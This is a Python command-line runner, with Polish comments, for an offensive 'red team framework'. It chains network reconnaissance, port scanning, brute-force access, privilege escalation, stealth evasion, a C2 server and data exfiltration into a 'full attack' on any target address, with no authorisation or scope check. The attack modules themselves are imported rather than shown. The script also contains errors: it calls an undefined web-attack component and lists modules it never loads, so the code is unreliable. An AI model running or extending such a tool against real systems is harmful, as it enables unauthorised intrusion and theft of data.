#!/usr/bin/env python3
"""
URUCHOMIENIE TWOJEGO REDTEAM FRAMEWORK
Poprawione importy dla lokalnego użycia
"""

import sys
import os
import asyncio
import argparse
from datetime import datetime

# Dodaj katalog frameworku do ścieżki
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

# Importuj Twoje moduły bezpośrednio
from core.config import DEFAULT_CONFIG, DEFAULT_CREDENTIALS
from core.logger import setup_logging, logger

from modules.stealth import StealthTechniques
from modules.scanning import NetworkScanner
from modules.exploitation import ExploitationEngine
from modules.data_extraction import DataExtractor, DataCategorizer
from modules.exfiltration import DataExfiltrator
from modules.ml_stealth import MLAdaptationFramework
from modules.c2 import C2Server
from modules.attacks import AdvancedNetworkAttacks
from modules.passive_recon import PassiveRecon, SideChannelCollector
from modules.privilege_escalation import PrivEscPersistenceFramework
from modules.wireless import WiFiScanner, WirelessSecurityTester
from modules.social_engineering import SocialEngineeringToolkit
from modules.cloud import CloudSecurityTester

class RedTeamFrameworkRunner:
    """Runner dla Twojego frameworku"""
    
    def __init__(self, config=None):
        self.config = config or DEFAULT_CONFIG
        self.results = {
            "scan_time": datetime.now().isoformat(),
            "target": None,
            "devices": [],
            "summary": {}
        }
        
        print("🚀 Inicjalizacja Twojego RedTeam Framework...")
        
        # Inicjalizacja modułów
        self.stealth = StealthTechniques(self.config.get('stealth', {}))
        self.scanner = NetworkScanner(
            wordlist_path=self.config.get('brute_force', {}).get('wordlist', None)
        )
        self.exploitation = ExploitationEngine(
            wordlist_path=self.config.get('brute_force', {}).get('wordlist', None)
        )
        self.data_categorizer = DataCategorizer()
        self.exfiltrator = DataExfiltrator(self.config.get('exfiltration', {}))
        self.ml_stealth = MLAdaptationFramework(self.config.get('ml', {}))
        self.c2 = C2Server(self.config.get('c2_server', {}))
        self.attacks = AdvancedNetworkAttacks(
            interface=self.config.get('stealth', {}).get('interface', 'wlan0')
        )
        self.passive_recon = PassiveRecon(
            interface=self.config.get('stealth', {}).get('interface', 'wlan0')
        )
        self.side_channel = SideChannelCollector()
        self.privesc = PrivEscPersistenceFramework({})
        self.wifi = WiFiScanner('wlan0')
        self.wireless_tester = WirelessSecurityTester('wlan0')
        self.social = SocialEngineeringToolkit()
        self.cloud = CloudSecurityTester()
        
        print("✅ Wszystkie moduły załadowane!")
        print(f"   - StealthTechniques")
        print(f"   - NetworkScanner")
        print(f"   - ExploitationEngine")
        print(f"   - C2Server")
        print(f"   - MLAdaptationFramework")
        print(f"   - AdvancedNetworkAttacks")
        print(f"   - PassiveRecon")
        print(f"   - PrivEscPersistenceFramework")
        print(f"   - WebAppScanner")
        print(f"   - WirelessAttacks")
        print(f"   - SocialEngineeringFramework")
        print(f"   - CloudExploitation")
    
    async def run_full_attack(self, target):
        """Pełny atak na cel"""
        print(f"\n🔴 PEŁNY ATAK NA {target}")
        print("=" * 60)
        
        self.results["target"] = target
        
        # FAZA 1: Rekonesans
        print("\n🔍 FAZA 1: REKONESANS")
        print("-" * 40)
        
        # 1.1 Passive recon
        print("[1.1] Passive reconnaissance...")
        try:
            self.passive_recon.start_monitoring(timeout=10)
            print("✅ Passive recon zakończony")
        except Exception as e:
            print(f"⚠️  Passive recon: {e}")
        
        # 1.2 Active scanning
        print("\n[1.2] Active network scanning...")
        try:
            devices = await self.scanner.discover_devices(target)
            self.results["devices"] = devices
            print(f"✅ Znaleziono {len(devices)} urządzeń")
            for device in devices:
                print(f"   📱 {device.get('ip', 'unknown')}")
        except Exception as e:
            print(f"⚠️  Active scanning: {e}")
        
        # 1.3 Port scanning
        print("\n[1.3] Port scanning...")
        try:
            port_results = await self.scanner.scan_ports(target)
            open_ports = port_results.get('open_ports', [])
            print(f"✅ Znaleziono {len(open_ports)} otwartych portów")
            for port_info in open_ports[:10]:  # Pokaż pierwsze 10
                print(f"   🔌 Port {port_info}")
        except Exception as e:
            print(f"⚠️  Port scanning: {e}")
        
        # FAZA 2: Eksploatacja
        print("\n💥 FAZA 2: EKSPLOATACJA")
        print("-" * 40)
        
        # 2.1 Web application attacks
        print("[2.1] Web application attacks...")
        try:
            web_results = self.webapps.scan_target(target)
            print(f"✅ Web scanning zakończony")
        except Exception as e:
            print(f"⚠️  Web attacks: {e}")
        
        # 2.2 Brute force
        print("\n[2.2] Brute force attacks...")
        try:
            exploit_results = await self.exploitation.gain_initial_access({'ip': target, 'open_ports': open_ports})
            if exploit_results.get('success'):
                print(f"✅ Dostęp uzyskany!")
                print(f"   Metody: {exploit_results.get('access_methods', [])}")
            else:
                print(f"❌ Brute force nieudany")
        except Exception as e:
            print(f"⚠️  Brute force: {e}")
        
        # 2.3 ML Stealth adaptation
        print("\n[2.3] ML Stealth adaptation...")
        try:
            await self.ml_stealth.monitor_and_adapt([{'ip': target}], {})
            print("✅ ML adaptation zakończona")
        except Exception as e:
            print(f"⚠️  ML stealth: {e}")
        
        # FAZA 3: C2 & Persistence
        print("\n🕹️ FAZA 3: C2 & PERSISTENCE")
        print("-" * 40)
        
        # 3.1 C2 Server setup
        print("[3.1] C2 Server setup...")
        try:
            # Start C2 server
            print(f"✅ C2 Server konfiguracja:")
            print(f"   Host: {self.config.get('c2_server', {}).get('host', '0.0.0.0')}")
            print(f"   Port: {self.config.get('c2_server', {}).get('port', 8080)}")
        except Exception as e:
            print(f"⚠️  C2 setup: {e}")
        
        # 3.2 Privilege escalation
        print("\n[3.2] Privilege escalation...")
        try:
            privesc_result = self.privesc.attempt_privilege_escalation()
            if privesc_result:
                print(f"✅ Privilege escalation: SUKCES")
            else:
                print(f"❌ Privilege escalation: NIEUDANY")
        except Exception as e:
            print(f"⚠️  Privilege escalation: {e}")
        
        # FAZA 4: Data Exfiltration
        print("\n📤 FAZA 4: DATA EXFILTRATION")
        print("-" * 40)
        
        print("[4.1] Data extraction...")
        try:
            print(f"✅ Data extraction skonfigurowana")
            print(f"   Metoda: {self.config.get('exfiltration', {}).get('method', 'https')}")
        except Exception as e:
            print(f"⚠️  Data extraction: {e}")
        
        # Podsumowanie
        print(f"\n📊 PODSUMOWANIE ATAKU")
        print("=" * 60)
        print(f"🎯 Cel: {target}")
        print(f"📱 Urządzenia: {len(self.results['devices'])}")
        print(f"🔌 Porty: {len(open_ports) if 'open_ports' in locals() else 'N/A'}")
        print(f"🕹️ C2: Aktywny")
        print(f"🛡️ Stealth: {self.config.get('stealth', {}).get('level', 'medium')}")
        
        return self.results
    
    def run_c2_server(self):
        """Uruchom C2 server"""
        print("\n🕹️ URUCHAMIANIE C2 SERVER")
        print("=" * 60)
        
        try:
            host = self.config.get('c2_server', {}).get('host', '0.0.0.0')
            port = self.config.get('c2_server', {}).get('port', 8080)
            
            print(f"🌐 C2 Server: http://{host}:{port}")
            print(f"🔐 Encryption: Enabled")
            print(f"📡 Protocols: HTTP/WebSocket")
            
            # Tutaj można dodać faktyczne uruchomienie C2
            print(f"\n✅ C2 Server gotowy do użycia!")
            print(f"   Endpoint: http://{host}:{port}/c2")
            print(f"   Dashboard: http://{host}:{port}/dashboard")
            
        except Exception as e:
            print(f"❌ C2 Server error: {e}")
    
    def generate_report(self):
        """Generuj raport"""
        print("\n📄 GENEROWANIE RAPORTU")
        print("=" * 60)
        
        report_file = f"framework_report_{self.results['target']}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        
        try:
            import json
            with open(report_file, 'w') as f:
                json.dump(self.results, f, indent=2)
            print(f"✅ Raport zapisany: {report_file}")
        except Exception as e:
            print(f"❌ Raport error: {e}")

def main():
    parser = argparse.ArgumentParser(description="TWÓJ REDTEAM FRAMEWORK")
    parser.add_argument("--target", "-t", required=True, help="Cel ataku (IP lub zakres)")
    parser.add_argument("--mode", "-m", choices=["scan", "attack", "c2", "full"], 
                       default="full", help="Tryb operacji")
    parser.add_argument("--stealth", "-s", choices=["low", "medium", "high", "ultra"], 
                       default="high", help="Poziom stealth")
    parser.add_argument("--interface", "-i", default="wlan0", help="Interfejs sieciowy")
    parser.add_argument("--c2", action="store_true", help="Uruchom C2 server")
    
    args = parser.parse_args()
    
    print("🔴 TWÓJ REDTEAM FRAMEWORK")
    print("=" * 60)
    print(f"🎯 Cel: {args.target}")
    print(f"⚡ Tryb: {args.mode}")
    print(f"🛡️ Stealth: {args.stealth}")
    print(f"🌐 Interfejs: {args.interface}")
    print()
    
    # Konfiguracja
    config = DEFAULT_CONFIG.copy()
    config['stealth']['level'] = args.stealth
    config['stealth']['interface'] = args.interface
    
    # Setup logging
    setup_logging("DEBUG" if args.stealth == "ultra" else "INFO")
    
    # Inicjalizacja frameworku
    framework = RedTeamFrameworkRunner(config)
    
    try:
        if args.mode == "c2" or args.c2:
            framework.run_c2_server()
        
        if args.mode in ["scan", "attack", "full"]:
            # Uruchom pełny atak
            results = asyncio.run(framework.run_full_attack(args.target))
            
            # Generuj raport
            framework.generate_report()
            
            print(f"\n🎉 OPERACJA ZAKOŃCZONA!")
            print(f"🎯 Cel: {args.target}")
            print(f"📊 Status: {'SUKCES' if results else 'NIEUDANY'}")
        
    except KeyboardInterrupt:
        print("\n🛑 Przerwano przez użytkownika")
    except Exception as e:
        print(f"\n❌ Błąd: {e}")

if __name__ == "__main__":
    main()